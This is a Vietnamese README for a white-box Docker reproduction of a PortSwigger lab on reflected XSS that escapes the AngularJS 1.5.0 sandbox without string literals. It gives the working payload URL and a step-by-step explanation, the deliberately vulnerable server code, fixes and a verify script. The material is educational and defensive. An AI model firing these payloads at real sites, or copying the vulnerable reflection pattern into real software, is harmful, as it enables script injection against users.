# Lab: Reflected XSS thoát sandbox AngularJS không dùng chuỗi (Bản tiếng Việt)

> **PortSwigger Web Security Academy — EXPERT** · tái hiện white-box (Node.js/Express + Docker)
>
> **Lab gốc:** [Reflected XSS with AngularJS sandbox escape without strings](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings)
> **Mục tiêu:** thực hiện một cuộc tấn công cross-site scripting thoát khỏi sandbox của AngularJS và gọi hàm `alert()`, **mà không dùng bất kỳ chuỗi ký tự nào** (không dùng dấu nháy đơn hay nháy kép).

Bản tái hiện thực hành, white-box: thay vì click mò, bạn đọc đúng mã nguồn khiến lab này giải được, lần theo luồng dữ liệu xuyên qua sandbox biểu thức của AngularJS, móc nối thủ thuật filter `orderBy`, rồi tái hiện lời giải trên container của riêng bạn.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up --build
```

| Service | URL | Chạy gì |
|---|---|---|
| `lab` | http://localhost:4900 | **Server lỗ hổng** (`server.js`, AngularJS 1.5.0) — tấn công vào đây |
| `lab-secure` | http://localhost:4901 | **Server đã fix** (`secure-server.js`, AngularJS 1.7.9) — đối chiếu, xem khác biệt |

Không có Docker? `npm install && npm start` (Node >= 18).

```bash
# Rebuild sau khi sửa code
docker compose up --build -d
# Xem log
docker compose logs -f lab
```

---

## 2. Thử thách

Ứng dụng là một trang tìm kiếm xây bằng **AngularJS 1.5.0** (vẫn còn expression sandbox). **Chuỗi query thô của URL** được reflect vào một attribute `ng-init`:

```html
<div ng-app>
  <p ng-init="${filtered}">Bạn đã tìm kiếm: {{ search }}</p>
</div>
```

Bộ lọc đầu vào loại bỏ dấu nháy đơn (`'`) và nháy kép (`"`) — đây là ràng buộc **"không dùng chuỗi"** (without strings). Bạn không thể viết `alert('x')` hay `alert("x")`.

Sandbox biểu thức của AngularJS (có trong các phiên bản 1.2–1.5) được thiết kế để chặn các biểu thức nguy hiểm như `alert(1)`. Thử thách là **thoát khỏi sandbox** và gọi `alert(1)` **mà không dùng bất kỳ chuỗi ký tự nào**.

---

## 3. Giải từng bước (bám sát solution chính thức)

### URL exploit

```
http://localhost:4900/?search=1&sp=toString().constructor.prototype;sp.charAt%3d%5b%5d.join;%5b1%5d%7corderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

**Solution chính thức của PortSwigger** (để tham chiếu):

```
?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

> **Lưu ý về bản điều chỉnh:** Exploit chính thức móc chuỗi trực tiếp `toString().constructor.prototype.charAt=[].join`. Trong sandbox của AngularJS 1.5.0, phép gán trực tiếp vào chuỗi `.constructor.prototype.X` sẽ kích hoạt kiểm tra `isecfn` (is constructor function — hàm khởi tạo không an toàn). Ta dùng một biến trung gian `sp` trên scope để né: `sp=toString().constructor.prototype;sp.charAt=[].join`. Chuỗi exploit giống hệt — sandbox vẫn bị phá vỡ theo cùng một cách.

Chuỗi query sau khi decode (những gì server reflect vào `ng-init` sau khi chuyển `&` thành `;`):

```
search=1;sp=toString().constructor.prototype;sp.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```

(`=1` ở cuối bị server lọc bỏ — nó sẽ gây lỗi lval trong parser của AngularJS và không liên quan đến exploit.)

### Cách hoạt động (từng bước)

Payload được inject vào `ng-init`, nên AngularJS đánh giá nó như một biểu thức nhiều câu lệnh, phân tách bởi `;`.

**Bước 1 — Lấy một chuỗi không dùng dấu ngoặc kép**

```js
toString()
```

`toString()` gọi trên scope object thực thi `Object.prototype.toString`, trả về chuỗi `"[object Object]"`. Ta có một giá trị chuỗi **mà không dùng bất kỳ ký tự ngoặc kép nào**.

**Bước 2 — Lấy `String.prototype` qua biến trung gian**

```js
sp = toString().constructor.prototype
```

- `toString()` trả về `"[object Object]"` (một chuỗi)
- `.constructor` là `String` (hàm khởi tạo String)
- `.prototype` là `String.prototype`
- Lưu vào biến scope `sp` để tránh kiểm tra `isecfn` của sandbox khi gán trực tiếp chuỗi lồng nhau

**Bước 3 — Ghi đè `String.prototype.charAt`**

```js
sp.charAt = [].join
```

Gán `[].join` (tức `Array.prototype.join`) vào `String.prototype.charAt`.

Giờ `String.prototype.charAt` đã bị **thay thế** bằng `Array.prototype.join`. Mọi lời gọi `someString.charAt(0)` giờ sẽ hành xử như gọi `.join(0)` trên chuỗi — nó ép chuỗi thành dạng array-like rồi join lại. Ví dụ, `"abc".charAt(0)` trả về `"a0b0c"` thay vì `"a"`.

**Bước 4 — Dựng chuỗi payload bằng `fromCharCode`**

```js
toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```

Gọi `String.fromCharCode(...)` với các mã ký tự:

| Mã | Ký tự |
|------|------|
| 120  | `x`  |
| 61   | `=`  |
| 97   | `a`  |
| 108  | `l`  |
| 101  | `e`  |
| 114  | `r`  |
| 116  | `t`  |
| 40   | `(`  |
| 49   | `1`  |
| 41   | `)`  |

Kết quả: chuỗi `"x=alert(1)"` — **được dựng mà không dùng bất kỳ ký tự ngoặc kép nào**.

**Bước 5 — Đưa qua filter `orderBy`**

```js
[1] | orderBy : toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```

Filter `orderBy` nhận mảng `[1]` và chuỗi predicate `"x=alert(1)"`.

Bên trong, `orderBy` làm đại loại như sau:

```js
// Kiểm tra tiền tố giảm dần (-) hoặc tăng dần (+)
var descending = predicate.charAt(0) === '-';
if (descending || predicate.charAt(0) === '+') {
    predicate = predicate.substring(1);
}
// ...
// Rồi parse predicate như một biểu thức AngularJS:
var getter = $parse(predicate);
```

Nhưng `predicate.charAt` giờ là `Array.prototype.join` (từ Bước 3)! Vậy `predicate.charAt(0)` KHÔNG trả về `"x"` — nó trả về rác (kết quả của việc gọi `.join(0)` trên chuỗi). Kiểm tra `-` hoặc `+` thất bại, nên predicate được giữ nguyên.

**Bước 6 — Vô hiệu hóa kiểm tra sandbox**

Khi `orderBy` gọi `$parse("x=alert(1)")`, sandbox của AngularJS kiểm tra biểu thức để đảm bảo nó không chứa cấu trúc nguy hiểm (như gọi `alert`). Các kiểm tra an toàn của sandbox dựa nội bộ vào `String.prototype.charAt` (ví dụ, `ensureSafeMemberName` dùng `charAt` để kiểm tra ký tự của định danh).

Vì `charAt` đã bị phá (nó là `Array.prototype.join`), các kiểm tra an toàn của sandbox **thất bại trong việc phát hiện** `alert` là hàm nguy hiểm. Sandbox coi như cho biểu thức đi qua.

**Bước 7 — `alert(1)` thực thi**

Biểu thức đã parse `x=alert(1)` được đánh giá:
- `alert(1)` được gọi → **XSS thành công**
- Giá trị trả về được gán vào `x` trên scope

---

## 4. White-box: code lỗ hổng trông như thế nào

Mọi thứ nằm trong [`server.js`](server.js):

```js
app.get('/', (req, res) => {
    // Lấy chuỗi query thô (mọi thứ sau dấu ?)
    const rawQuery = req.url.includes('?')
        ? req.url.split('?').slice(1).join('?')
        : '';

    // URL-decode
    let decoded;
    try { decoded = decodeURIComponent(rawQuery); }
    catch(e) { decoded = rawQuery; }

    // Chuyển & thành ; (AngularJS 1.5.0 không hỗ trợ & như toán tử)
    let expression = decoded.replace(/&/g, ';');
    // Bỏ =N ở cuối (gây lỗi lval, không liên quan exploit)
    expression = expression.replace(/=\d+$/, '');

    // Bộ lọc đầu vào: chặn nháy đơn và nháy kép ("không dùng chuỗi")
    const filtered = expression.replace(/['"]/g, '');

    // LỖ HỔNG: chuỗi query thô được reflect vào attribute ng-init
    const html = `...<p ng-init="${filtered}">Bạn đã tìm kiếm: {{ search }}</p>...`;
    res.send(html);
});
```

**Luồng dữ liệu của cuộc tấn công:**

```
URL của attacker
   │  ?search=1&sp=toString().constructor.prototype;sp.charAt=[].join;
   │  [1]|orderBy:toString().constructor.fromCharCode(120,61,...,41)=1
   ▼
GET /
   │
   ├─ chuỗi query thô được URL-decode
   ├─ & chuyển thành ; (dấu phân tách câu lệnh)
   ├─ =1 ở cuối bị lọc bỏ
   ├─ nháy đơn/nháy kép bị lọc  →  bộ lọc "không dùng chuỗi"
   └─ phần còn lại được đặt nguyên văn vào:  ng-init="..."
         │
         ▼
   AngularJS bootstrap → đánh giá ng-init như biểu thức
         │
         ├─ search=1                          (đặt biến search)
         ├─ sp=toString().constructor.prototype  (sp = String.prototype)
         ├─ sp.charAt=[].join                 (phá charAt)
         ├─ fromCharCode(...) → "x=alert(1)"  (dựng chuỗi payload)
         ├─ [1]|orderBy:"x=alert(1)"
         │     ├─ orderBy gọi predicate.charAt(0) → lỗi, trả về rác
         │     ├─ kiểm tra tiền tố thất bại → predicate giữ nguyên
         │     └─ $parse("x=alert(1)") → kiểm tra sandbox dùng charAt lỗi
         │           → sandbox không phát hiện 'alert' là hàm nguy hiểm
         ▼
   x = alert(1)  →  alert(1) chạy  →  XSS thành công
```

### Tại sao sandbox quan trọng

AngularJS 1.2–1.5 đi kèm **expression sandbox** kiểm tra biểu thức trước khi đánh giá, chặn truy cập các global nguy hiểm như `window`, `document`, `alert`, v.v. Các kiểm tra của sandbox nội bộ dùng `String.prototype.charAt` để phân tích định danh và nội dung chuỗi (cụ thể trong `ensureSafeMemberName` và lexer).

Bằng cách ghi đè `charAt` bằng `Array.prototype.join`, ta **phá khả năng kiểm tra chuỗi của sandbox**, khiến nó không phát hiện được `alert` là lời gọi hàm nguy hiểm. Biểu thức `x=alert(1)` trôi qua sandbox bị phá vỡ và thực thi.

### Tại sao cần biến trung gian `sp`

Trong sandbox của AngularJS 1.5.0, phép gán trực tiếp vào chuỗi lồng nhau `.constructor.prototype.X` sẽ kích hoạt kiểm tra an toàn `isecfn` (is constructor function). Bằng cách lưu `String.prototype` vào biến scope `sp` trước, phép gán tiếp theo `sp.charAt = [].join` được coi là phép gán thuộc tính bình thường trên một object thường — sandbox không gắn cờ.

---

## 5. Cách khắc phục ([`secure-server.js`](secure-server.js))

Bản build bảo mật (port **4901**) áp dụng ba cách fix:

### Fix #1 — Không bao giờ reflect đầu vào thô vào ngữ cảnh biểu thức AngularJS

```js
// LỖ HỔNG: chuỗi query thô trong ng-init (ngữ cảnh biểu thức = code)
<p ng-init="${filtered}">

// AN TOÀN: chỉ tham số search, HTML-escape, nhúng như chuỗi JSON (data)
<p ng-init="search = ${JSON.stringify(safeSearch)}">
```

Server bảo mật chỉ đọc `req.query.search`, HTML-escape nó, và nhúng như một **chuỗi ký tự JSON** bên trong `ng-init`. AngularJS đánh giá `search = "..."` như một phép gán đơn giản giá trị chuỗi — đó là **dữ liệu, không phải code**. Dù sandbox có bị bypass, cũng không có expression injection vì attacker không thể thoát khỏi chuỗi ký tự (dấu ngoặc kép đã được HTML-escape, và JSON.stringify tạo ra chuỗi an toàn).

### Fix #2 — Nâng cấp lên AngularJS 1.7.9 (đã gỡ sandbox)

AngularJS 1.6+ **đã gỡ bỏ hoàn toàn expression sandbox**. Biểu thức giờ được đánh giá như JavaScript thuần với full trust. Nghe có vẻ nguy hiểm, nhưng điều này an toàn **miễn là đầu vào người dùng không bao giờ được đặt vào ngữ cảnh biểu thức** (Fix #1 đảm bảo điều đó). Sandbox vốn là một lớp phòng thủ yếu — nó liên tục bị bypass (lab này là một trong nhiều bypass đã được công bố).

### Fix #3 — Content-Security-Policy (phòng thủ chiều sâu)

```js
res.setHeader('Content-Security-Policy',
    "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'");
```

Dù có XSS nào đó được đưa vào, inline script cũng sẽ bị CSP chặn.

### Bảng so sánh

| Đầu vào tấn công | Lỗ hổng (4900) | Đã fix (4901) |
|---|---|---|
| Payload thoát sandbox | **alert(1) chạy** | Payload bị coi là data, không thực thi |
| `?search=<script>alert(1)</script>` | Reflect vào ng-init | HTML-escape, hiển thị như text trong `{{ }}` |
| Chuỗi exploit đầy đủ | Sandbox bị bypass, alert chạy | Chỉ đọc param `search`, bỏ qua phần còn lại, giá trị được escape |

---

## 6. Tự động kiểm chứng

```bash
cd tests
npm install puppeteer
node verify.js
```

Output mong đợi:

```
========================================
  AngularJS Sandbox Escape (without strings)
  Verify Script
========================================

=== Testing VULNERABLE server (port 4900) ===
[OK]   alert() was called on vulnerable server! message="1"
[OK]   alert message is "1" (correct: alert(1))

=== Testing SECURE server (port 4901) ===
[OK]   alert() was NOT called on secure server (correct)
[OK]   String.prototype.charAt is intact on secure server (returns "a")

=== Testing normal page (no exploit) ===
[OK]   Normal page renders with correct title "Search"
[OK]   Page shows search results section
[OK]   No alert on normal page (correct)

========================================
  Results: 7 passed, 0 failed
========================================

RESULT: SOLVED
```

---

## 6. Checklist học tập

- [ ] Giải thích expression sandbox của AngularJS tồn tại để làm gì và bảo vệ chống lại cái gì.
- [ ] Giải thích `toString()` trên scope object trả về chuỗi như thế nào mà không dùng dấu ngoặc kép.
- [ ] Giải thích tại sao cần biến trung gian (`sp`) để né kiểm tra `isecfn`.
- [ ] Giải thích thủ thuật filter `orderBy`: ghi đè `charAt` phá sandbox như thế nào.
- [ ] Giải thích tại sao dùng `fromCharCode` để dựng chuỗi payload.
- [ ] Giải thích `orderBy` nội bộ gọi `$parse` trên chuỗi predicate như thế nào.
- [ ] Tái hiện URL exploit trên `localhost:4900`.
- [ ] Giải thích tại sao nâng cấp AngularJS 1.6+ (gỡ sandbox) là một fix hợp lệ **khi kết hợp với không reflect vào ngữ cảnh biểu thức**.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Reflected XSS with AngularJS sandbox escape without strings](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings).*
